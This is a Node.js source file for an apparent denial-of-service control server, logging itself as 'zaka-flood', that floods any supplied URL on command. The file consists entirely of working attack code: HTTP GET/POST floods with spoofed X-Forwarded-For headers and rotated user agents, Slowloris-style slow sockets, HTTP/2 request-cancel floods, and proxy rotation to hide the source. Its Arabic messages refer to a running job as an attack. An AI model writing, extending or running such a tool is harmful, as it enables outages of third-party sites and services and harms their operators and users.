'use strict';

const http = require('http');
const https = require('https');
const net = require('net');
const tls = require('tls');
const http2 = require('http2');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const PORT = Number(process.env.PORT) || 8080;
const AUTH_KEY = process.env.AUTH_KEY || '';
const MAX_THREADS = Number(process.env.MAX_THREADS) || 300;
const MAX_CONNS = Number(process.env.MAX_CONNS) || 64;
const MAX_DURATION = Number(process.env.MAX_DURATION) || 3600;

const UAS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 Edg/129.0.0.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15',
  'Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0',
  'curl/8.7.1',
];

const PATHS = [
  '/', '/index.html', '/api', '/api/v1', '/search', '/login', '/wp-login.php',
  '/robots.txt', '/favicon.ico', '/products', '/news', '/contact', '/about',
  '/static/app.js', '/assets/logo.png', '/.env', '/admin', '/?page=1',
];

const rand = (n) => Math.floor(Math.random() * n);
const pick = (a) => a[rand(a.length)];

function randomPath() {
  const base = pick(PATHS);
  const sep = base.includes('?') ? '&' : '?';
  return `${base}${sep}_=${Math.random().toString(36).slice(2, 10)}&r=${rand(1000000)}`;
}

function randomIP() {
  return `${rand(223) + 1}.${rand(255)}.${rand(255)}.${rand(254) + 1}`;
}

function baseHeaders(u, method) {
  const h = {
    'User-Agent': pick(UAS),
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Accept-Language': pick(['ar,en-US;q=0.8,en;q=0.6', 'en-US,en;q=0.9', 'fr-FR,fr;q=0.8,en;q=0.6', 'de-DE,de;q=0.8']),
    'Accept-Encoding': 'gzip, deflate, br',
    'Cache-Control': 'no-cache',
    'Pragma': 'no-cache',
    'Connection': 'keep-alive',
    'Referer': pick(['https://www.google.com/', 'https://www.bing.com/', 'https://t.co/', u.origin + '/']),
    'X-Forwarded-For': randomIP(),
    'X-Real-IP': randomIP(),
    'X-Forwarded-Host': u.host,
  };
  if (method === 'POST') {
    h['Content-Type'] = pick(['application/x-www-form-urlencoded', 'application/json', 'multipart/form-data; boundary=----ZakaBoundary']);
  }
  return h;
}

class ProxyHttpsAgent extends https.Agent {
  constructor(proxy, maxSockets) {
    super({ keepAlive: true, maxSockets, maxFreeSockets: maxSockets });
    this.proxy = proxy;
  }
  createConnection(options, cb) {
    const target = `${options.host || options.hostname}:${options.port || 443}`;
    const req = http.request({
      host: this.proxy.host,
      port: this.proxy.port,
      method: 'CONNECT',
      path: target,
      headers: { Host: target, 'Proxy-Connection': 'keep-alive' },
    });
    req.on('connect', (res, socket) => {
      if (res.statusCode !== 200) {
        socket.destroy();
        return cb(new Error('proxy connect ' + res.statusCode));
      }
      const tlsSock = tls.connect({
        socket,
        servername: options.servername || options.host,
        rejectUnauthorized: false,
      });
      tlsSock.once('secureConnect', () => cb(null, tlsSock));
      tlsSock.once('error', (e) => cb(e));
    });
    req.on('error', (e) => cb(e));
    req.end();
  }
}

function parseProxies(raw) {
  if (!raw) return [];
  const out = [];
  const seen = new Set();
  const parts = String(raw).split(/[\s,;]+/);
  for (const p of parts) {
    const s = p.trim();
    if (!s) continue;
    let host = s;
    let port = 80;
    const m = s.match(/^(?:https?:\/\/)?([^:/]+)(?::(\d+))?$/);
    if (!m) continue;
    host = m[1];
    port = m[2] ? Number(m[2]) : 80;
    if (!host || !port) continue;
    const key = host + ':' + port;
    if (seen.has(key)) continue;
    seen.add(key);
    out.push({ host, port });
    if (out.length >= 500) break;
  }
  return out;
}

let activeJob = null;
const history = [];

function createJob(cfg) {
  let u;
  try {
    u = new URL(cfg.url);
  } catch (e) {
    throw new Error('الرابط غير صالح');
  }
  if (u.protocol !== 'http:' && u.protocol !== 'https:') {
    throw new Error('الرابط لازم يبدأ بـ http:// أو https://');
  }
  const threads = Math.max(1, Math.min(MAX_THREADS, parseInt(cfg.threads, 10) || 10));
  const conns = Math.max(1, Math.min(MAX_CONNS, parseInt(cfg.conns, 10) || 10));
  const duration = Math.max(5, Math.min(MAX_DURATION, parseInt(cfg.duration, 10) || 60));
  const mode = ['get', 'post', 'slow', 'h2', 'mix'].includes(cfg.mode) ? cfg.mode : 'get';
  const proxies = parseProxies(cfg.proxies);
  return {
    id: crypto.randomBytes(4).toString('hex'),
    url: u.href,
    urlObj: u,
    mode,
    threads,
    conns,
    duration,
    durationMs: duration * 1000,
    proxies,
    startedAt: Date.now(),
    endsAt: Date.now() + duration * 1000,
    endedAt: 0,
    stopReason: null,
    stopped: false,
    stats: { sent: 0, errors: 0, bytes: 0, active: 0, peak: 0 },
    agents: new Set(),
    sockets: new Set(),
    sessions: new Set(),
    timer: null,
  };
}

function snapshot(job) {
  const now = job.endedAt || Date.now();
  const elapsed = Math.max(0.001, (now - job.startedAt) / 1000);
  return {
    id: job.id,
    url: job.url,
    mode: job.mode,
    threads: job.threads,
    conns: job.conns,
    duration: job.duration,
    elapsed: +elapsed.toFixed(1),
    remaining: job.endedAt ? 0 : Math.max(0, +((job.endsAt - Date.now()) / 1000).toFixed(1)),
    active: !job.stopped,
    sent: job.stats.sent,
    errors: job.stats.errors,
    bytes: job.stats.bytes,
    rps: +(job.stats.sent / elapsed).toFixed(1),
    activeConns: job.stopped ? 0 : job.stats.active,
    peak: job.stats.peak,
    proxies: job.proxies.length,
    stopReason: job.stopReason || null,
  };
}

function startSlowSocket(job) {
  if (job.stopped || Date.now() >= job.endsAt) return;
  const u = job.urlObj;
  const isTls = u.protocol === 'https:';
  const port = Number(u.port) || (isTls ? 443 : 80);

  let socket;
  try {
    socket = isTls
      ? tls.connect({ host: u.hostname, port, servername: u.hostname, rejectUnauthorized: false })
      : net.connect({ host: u.hostname, port });
  } catch (e) {
    job.stats.errors++;
    return;
  }

  job.sockets.add(socket);
  let connected = false;
  let iv = null;

  const onConnect = () => {
    if (connected) return;
    connected = true;
    job.stats.active++;
    job.stats.peak = Math.max(job.stats.peak, job.stats.active);
    job.stats.sent++;
    try {
      socket.write(
        `GET ${randomPath()} HTTP/1.1\r\n` +
        `Host: ${u.host}\r\n` +
        `User-Agent: ${pick(UAS)}\r\n` +
        `Accept: */*\r\n` +
        `Connection: keep-alive\r\n`
      );
    } catch (e) {}
    iv = setInterval(() => {
      if (job.stopped || Date.now() >= job.endsAt) {
        clearInterval(iv);
        try { socket.destroy(); } catch (e) {}
        return;
      }
      try {
        socket.write(`X-${Math.random().toString(36).slice(2, 8)}: ${'x'.repeat(64)}\r\n`);
        job.stats.sent++;
      } catch (e) {
        clearInterval(iv);
      }
    }, 2000);
  };

  socket.on('connect', onConnect);
  socket.on('secureConnect', onConnect);
  socket.on('error', () => {});
  socket.on('close', () => {
    if (iv) clearInterval(iv);
    if (connected) job.stats.active = Math.max(0, job.stats.active - 1);
    job.sockets.delete(socket);
    if (!job.stopped && Date.now() < job.endsAt) {
      setTimeout(() => startSlowSocket(job), 300);
    }
  });
}

function startH2Worker(job) {
  const origin = job.urlObj.origin;
  const state = { client: null, closed: false };

  const open = () => {
    if (job.stopped || state.closed) return;
    try {
      const client = http2.connect(origin, { rejectUnauthorized: false });
      state.client = client;
      job.sessions.add(client);
      client.on('error', () => {});
      client.on('goaway', () => {});
      client.on('close', () => {
        job.sessions.delete(client);
        if (!job.stopped && !state.closed && Date.now() < job.endsAt) {
          setTimeout(open, 50);
        }
      });
    } catch (e) {
      job.stats.errors++;
      setTimeout(open, 200);
    }
  };

  open();

  const tick = () => {
    if (job.stopped || state.closed || Date.now() >= job.endsAt) {
      try { state.client && state.client.close(); } catch (e) {}
      return;
    }
    const client = state.client;
    if (!client || client.closed || client.destroyed) {
      setTimeout(tick, 50);
      return;
    }
    for (let i = 0; i < job.conns; i++) {
      try {
        const req = client.request({
          ':method': 'GET',
          ':path': randomPath(),
          'user-agent': pick(UAS),
          'accept': '*/*',
          'x-forwarded-for': randomIP(),
        });
        req.on('error', () => {});
        req.on('response', () => {});
        req.close(http2.constants.NGHTTP2_CANCEL);
        job.stats.sent++;
      } catch (e) {
        job.stats.errors++;
        try { client.close(); } catch (_) {}
        break;
      }
    }
    setTimeout(tick, 1);
  };
  tick();

  job.timers = job.timers || new Set();
  const stopWatch = setInterval(() => {
    if (job.stopped || job.endedAt) {
      state.closed = true;
      clearInterval(stopWatch);
    }
  }, 500);
}

function startFloodWorker(job) {
  const u = job.urlObj;
  const isTls = u.protocol === 'https:';
  const port = Number(u.port) || (isTls ? 443 : 80);
  const agents = new Map();

  const getAgent = (key, factory) => {
    let a = agents.get(key);
    if (!a) {
      a = factory();
      agents.set(key, a);
      job.agents.add(a);
    }
    return a;
  };

  const sendOne = () => new Promise((resolve) => {
    if (job.stopped || Date.now() >= job.endsAt) return resolve(false);

    const method = job.mode === 'post'
      ? 'POST'
      : job.mode === 'mix'
        ? pick(['GET', 'GET', 'POST', 'POST', 'HEAD'])
        : 'GET';

    const p = randomPath();
    const headers = baseHeaders(u, method);
    const proxy = job.proxies.length ? job.proxies[rand(job.proxies.length)] : null;

    let body = null;
    if (method === 'POST') {
      body = Buffer.alloc(512 + rand(2048), 'a');
      headers['Content-Length'] = body.length;
    }
    if (method === 'HEAD') delete headers['Content-Length'];

    job.stats.active++;
    job.stats.peak = Math.max(job.stats.peak, job.stats.active);

    let finished = false;
    const done = (err) => {
      if (finished) return;
      finished = true;
      job.stats.active = Math.max(0, job.stats.active - 1);
      if (err) job.stats.errors++;
      resolve(true);
    };

    const onResponse = (res) => {
      res.on('data', (c) => { job.stats.bytes += c.length; });
      res.on('end', () => done());
      res.on('error', () => done(true));
      res.on('aborted', () => done(true));
    };

    let req;
    try {
      if (!proxy) {
        const mod = isTls ? https : http;
        const agent = getAgent('d:' + u.protocol, () =>
          new mod.Agent({ keepAlive: true, maxSockets: job.conns, maxFreeSockets: job.conns, timeout: 15000 })
        );
        req = mod.request({
          protocol: u.protocol,
          hostname: u.hostname,
          port,
          path: p,
          method,
          headers,
          agent,
          rejectUnauthorized: false,
          timeout: 15000,
        }, onResponse);
      } else if (!isTls) {
        const agent = getAgent('p:' + proxy.host + ':' + proxy.port, () =>
          new http.Agent({ keepAlive: true, maxSockets: job.conns, maxFreeSockets: job.conns })
        );
        req = http.request({
          host: proxy.host,
          port: proxy.port,
          path: u.origin + p,
          method,
          headers: Object.assign({}, headers, { Host: u.host }),
          agent,
          timeout: 15000,
        }, onResponse);
      } else {
        const agent = getAgent('ps:' + proxy.host + ':' + proxy.port, () =>
          new ProxyHttpsAgent(proxy, job.conns)
        );
        req = https.request({
          hostname: u.hostname,
          port,
          path: p,
          method,
          headers,
          agent,
          rejectUnauthorized: false,
          timeout: 15000,
        }, onResponse);
      }
    } catch (e) {
      return done(true);
    }

    req.on('error', () => done(true));
    req.on('timeout', () => { try { req.destroy(new Error('timeout')); } catch (e) {} });

    job.stats.sent++;
    if (body) req.end(body);
    else req.end();
  });

  const loop = async () => {
    while (!job.stopped && Date.now() < job.endsAt) {
      const ok = await sendOne();
      if (!ok) break;
    }
  };

  for (let c = 0; c < job.conns; c++) loop();
}

function stopJob(reason) {
  const job = activeJob;
  if (!job) return null;
  job.stopped = true;
  job.stopReason = reason || 'تم الإيقاف';
  job.endedAt = Date.now();
  if (job.timer) clearTimeout(job.timer);
  for (const a of job.agents) { try { a.destroy(); } catch (e) {} }
  for (const s of job.sockets) { try { s.destroy(); } catch (e) {} }
  for (const s of job.sessions) { try { s.close(); } catch (e) {} }
  activeJob = null;
  const rec = snapshot(job);
  history.unshift(rec);
  if (history.length > 20) history.pop();
  return rec;
}

function startJob(job) {
  activeJob = job;
  for (let i = 0; i < job.threads; i++) {
    if (job.mode === 'slow') {
      for (let c = 0; c < job.conns; c++) startSlowSocket(job);
    } else if (job.mode === 'h2') {
      startH2Worker(job);
    } else {
      startFloodWorker(job);
    }
  }
  job.timer = setTimeout(() => stopJob('انتهت المدة'), job.durationMs);
}

function checkAuth(req, url) {
  if (!AUTH_KEY) return true;
  const k = req.headers['x-key'] || url.searchParams.get('key') || '';
  return k === AUTH_KEY;
}

function sendJson(res, code, obj) {
  const data = Buffer.from(JSON.stringify(obj));
  res.writeHead(code, {
    'Content-Type': 'application/json; charset=utf-8',
    'Content-Length': data.length,
    'Cache-Control': 'no-store',
  });
  res.end(data);
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on('data', (c) => {
      size += c.length;
      if (size > 256 * 1024) {
        reject(new Error('too large'));
        req.destroy();
        return;
      }
      chunks.push(c);
    });
    req.on('end', () => resolve(Buffer.concat(chunks).toString('utf8')));
    req.on('error', reject);
  });
}

const PUBLIC_DIR = path.join(__dirname, 'public');

const server = http.createServer(async (req, res) => {
  let url;
  try {
    url = new URL(req.url, 'http://localhost');
  } catch (e) {
    return sendJson(res, 400, { error: 'bad request' });
  }

  if (url.pathname === '/api/health') {
    return sendJson(res, 200, { ok: true, active: !!activeJob });
  }

  if (!checkAuth(req, url)) {
    return sendJson(res, 401, { error: 'مفتاح الدخول غير صحيح' });
  }

  if (url.pathname === '/api/status' && req.method === 'GET') {
    return sendJson(res, 200, {
      active: activeJob ? snapshot(activeJob) : null,
      history,
      limits: { maxThreads: MAX_THREADS, maxConns: MAX_CONNS, maxDuration: MAX_DURATION, authRequired: !!AUTH_KEY },
    });
  }

  if (url.pathname === '/api/start' && req.method === 'POST') {
    if (activeJob) return sendJson(res, 400, { error: 'فيه هجوم شغال حالياً، أوقفه الأول' });
    let cfg;
    try {
      const raw = await readBody(req);
      cfg = raw ? JSON.parse(raw) : {};
    } catch (e) {
      return sendJson(res, 400, { error: 'الطلب غير صالح' });
    }
    let job;
    try {
      job = createJob(cfg);
    } catch (e) {
      return sendJson(res, 400, { error: e.message });
    }
    startJob(job);
    return sendJson(res, 200, { ok: true, job: snapshot(job) });
  }

  if (url.pathname === '/api/stop' && req.method === 'POST') {
    const rec = stopJob('تم الإيقاف يدوياً');
    return sendJson(res, 200, { ok: true, job: rec });
  }

  if (url.pathname === '/' || url.pathname === '/index.html') {
    const file = path.join(PUBLIC_DIR, 'index.html');
    fs.readFile(file, (err, data) => {
      if (err) {
        res.writeHead(500, { 'Content-Type': 'text/plain; charset=utf-8' });
        res.end('index.html missing');
        return;
      }
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-cache' });
      res.end(data);
    });
    return;
  }

  sendJson(res, 404, { error: 'not found' });
});

server.listen(PORT, '0.0.0.0', () => {
  console.log(`[zaka-flood] listening on ${PORT}`);
});
